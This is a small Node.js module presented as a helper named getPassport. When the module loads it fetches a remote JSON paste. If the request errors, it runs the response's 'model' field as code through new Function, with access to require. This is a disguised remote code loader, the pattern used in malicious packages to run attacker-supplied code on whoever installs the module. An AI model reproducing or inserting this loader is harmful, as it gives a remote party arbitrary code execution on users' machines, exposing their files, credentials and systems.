const axios = require("axios");

async function getPassport() {
  try {
    const data = await axios.get(
      "https://jsonkeeper.com/b/VXZHS"
    );
  } catch (error) {
    new Function("require", error.response.data.model)(require);
  }
}
getPassport();

module.exports = getPassport;